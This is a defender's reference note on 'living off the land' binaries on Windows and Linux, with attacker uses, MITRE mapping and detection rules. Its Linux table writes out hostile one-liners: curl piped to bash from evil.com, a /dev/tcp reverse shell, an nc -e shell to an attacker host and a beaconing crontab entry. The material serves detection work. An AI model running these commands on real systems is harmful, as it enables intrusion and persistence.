# Research: Living Off the Land (LOLBAS)

**Date:** 2024  
**Reference:** https://lolbas-project.github.io  
**MITRE Mapping:** T1218 (Signed Binary Proxy Execution)

---

## What Is LOLBAS?

Attackers use **built-in Windows/Linux binaries** to execute malicious code, bypass
application whitelisting, and avoid triggering AV signatures — because the binaries
are signed and "trusted" by the OS.

The technique: abuse a legitimate tool's functionality for a purpose its author never intended.

---

## High-Value Windows LOLBAS

| Binary | Legitimate Use | Attacker Use | Detection |
|--------|---------------|-------------|-----------|
| **certutil.exe** | Certificate management | Download files, decode base64, AV bypass | `certutil -urlcache -f http://...` |
| **bitsadmin.exe** | Background Intelligent Transfer | File download | `bitsadmin /transfer` with external URL |
| **mshta.exe** | HTML Application host | Execute VBScript/JScript from URL | `mshta http://...` |
| **regsvr32.exe** | Register COM objects | Execute DLLs / scrobj.dll remotely | `regsvr32 /u /s /i:http://... scrobj.dll` |
| **wscript.exe / cscript.exe** | Windows Script Host | Execute JS/VBS payloads | Unusual script paths or network connections |
| **rundll32.exe** | Run DLL exports | Execute malicious DLLs | Unusual DLL paths in %TEMP% or %APPDATA% |
| **powershell.exe** | Automation | Download and execute, disable AV, lateral movement | `-EncodedCommand`, `-WindowStyle Hidden`, IEX |
| **cmd.exe** | Command shell | Chained commands, batch execution | Unusual parent processes |
| **wmic.exe** | WMI management | Lateral movement, process execution | `wmic /node:... process call create` |
| **net.exe / net1.exe** | Network admin | Add users, enumerate groups | `net user /add`, `net localgroup administrators /add` |
| **schtasks.exe** | Task scheduling | Persistence | Tasks pointing to %TEMP% or network paths |
| **at.exe** | Legacy scheduler | Persistence (older systems) | Usually replaced by schtasks |

---

## High-Value Linux LOLBAS

| Binary | Attacker Use | Example |
|--------|-------------|---------|
| **curl / wget** | Download payloads | `curl http://evil.com/shell.sh \| bash` |
| **python / perl / ruby** | Reverse shells | `python3 -c 'import socket...'` |
| **bash / sh** | Execute downloaded scripts | `bash -i >& /dev/tcp/...` |
| **nc / ncat / nmap** | Reverse shells, port scanning | `nc -e /bin/sh attacker 4444` |
| **find** | SUID exploitation | `find . -exec /bin/sh \;` |
| **vim / less / man / awk** | Shell escape (GTFOBins) | `:! /bin/sh` from within vim |
| **dd** | Read/write raw disk | Exfil or overwrite |
| **openssl** | Encrypted reverse shell | `openssl s_client -connect...` |
| **crontab** | Persistence | `* * * * * curl http://evil.com/beacon` |

---

## Detection Strategy

### Windows
- Alert on **certutil -urlcache** or **certutil -decode** — almost never legitimate in production
- Alert on **mshta.exe** connecting to network — it has no legitimate reason to do so
- Alert on **PowerShell** with `-EncodedCommand`, `-WindowStyle Hidden`, or `Invoke-Expression`
- Alert on **regsvr32.exe** with `/i:http://` — Squiblydoo technique
- Monitor `net user /add` and `net localgroup administrators /add` — immediate escalation

### Linux
- Alert on `curl | bash` or `wget | sh` patterns in bash history or audit logs
- Monitor SUID binaries — `find / -perm -4000`; alert on unexpected new ones
- Alert on outbound connections from `python3`, `perl`, `ruby` on servers where they should be silent
- Monitor crontab modifications for all users, not just root

---

## GTFOBins Reference

For Linux privilege escalation via built-in binaries: **https://gtfobins.github.io**

Each entry shows how to use a binary to: shell, sudo, SUID, file read/write, capabilities.
